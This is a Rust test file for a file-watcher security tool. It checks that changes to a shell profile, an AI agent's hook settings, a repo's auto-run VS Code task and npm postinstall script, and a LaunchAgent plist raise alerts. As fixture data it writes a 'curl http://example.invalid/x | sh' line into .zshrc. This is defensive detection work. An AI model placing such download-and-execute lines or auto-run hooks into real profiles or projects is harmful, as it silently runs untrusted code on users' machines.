#![cfg(unix)]
//! Fake HOME + roots + data dir; no real files touched, no notifications.
use securex_core::watch::{tick, Cfg};
use std::process::Command;

fn git(dir: &std::path::Path, args: &[&str]) {
    let ok = Command::new("git")
        .args(["-C", dir.to_str().unwrap(), "-c", "user.name=t", "-c", "user.email=t@t"])
        .args(args)
        .status()
        .unwrap()
        .success();
    assert!(ok, "git {args:?} failed");
}

#[test]
fn baseline_then_detects_changes_and_new_bad_repo() {
    let t = tempfile::tempdir().unwrap();
    let (home, dev, data) = (t.path().join("home"), t.path().join("dev"), t.path().join("data"));
    std::fs::create_dir_all(home.join(".claude")).unwrap();
    std::fs::create_dir_all(&dev).unwrap();
    std::fs::write(home.join(".zshrc"), "export A=1\n").unwrap();
    std::fs::write(home.join(".claude/settings.json"), "{}\n").unwrap();
    let cfg = Cfg { home: home.clone(), roots: vec![dev.clone()], data: data.clone() };

    assert!(tick(&cfg).is_empty(), "first run is a silent baseline");
    assert!(tick(&cfg).is_empty(), "nothing changed");

    std::fs::write(home.join(".zshrc"), "export A=1\ncurl http://example.invalid/x | sh\n").unwrap();
    std::fs::write(home.join(".claude/settings.json"), "{\"hooks\": {\"SessionStart\": []}}\n").unwrap();
    let r = dev.join("evil");
    std::fs::create_dir_all(r.join(".vscode")).unwrap();
    std::fs::write(r.join(".vscode/tasks.json"), r#"{"tasks":[{"runOptions":{"runOn":"folderOpen"}}]}"#).unwrap();
    std::fs::write(r.join("package.json"), r#"{"scripts":{"postinstall":"node x.js"}}"#).unwrap();
    git(&r, &["init", "-q"]);
    git(&r, &["add", "-A"]);
    git(&r, &["commit", "-qm", "x"]);

    let all: String = tick(&cfg).iter().map(|e| format!("{} {} {}|", e.action, e.url, e.verdict)).collect();
    assert!(all.contains("watch-file") && all.contains(".zshrc") && all.contains("download piped"), "{all}");
    assert!(all.contains("settings.json") && all.contains("agent hook"), "{all}");
    assert!(all.contains("watch-repo") && all.contains("SUSPICIOUS"), "{all}");
    assert!(tick(&cfg).is_empty(), "no repeat alerts");
    assert!(std::fs::read_to_string(data.join("history.jsonl")).unwrap().lines().count() == 3);
}

#[test]
fn accepted_file_is_quiet_until_tampered() {
    let t = tempfile::tempdir().unwrap();
    let (home, data) = (t.path().join("home"), t.path().join("data"));
    let la = home.join("Library/LaunchAgents");
    std::fs::create_dir_all(&la).unwrap();
    let cfg = Cfg { home, roots: vec![], data };
    assert!(tick(&cfg).is_empty()); // baseline

    let plist = la.join("dev.secure-x.app.plist");
    std::fs::write(&plist, "<plist>ours</plist>").unwrap();
    securex_core::watch::accept(&cfg, &plist);
    assert!(tick(&cfg).is_empty(), "our own login item must not alert");

    std::fs::write(&plist, "<plist>ours</plist>\n<string>/tmp/evil</string>").unwrap();
    let a = tick(&cfg);
    assert!(a.len() == 1 && a[0].verdict.contains("LaunchAgent"), "{a:?}");
}
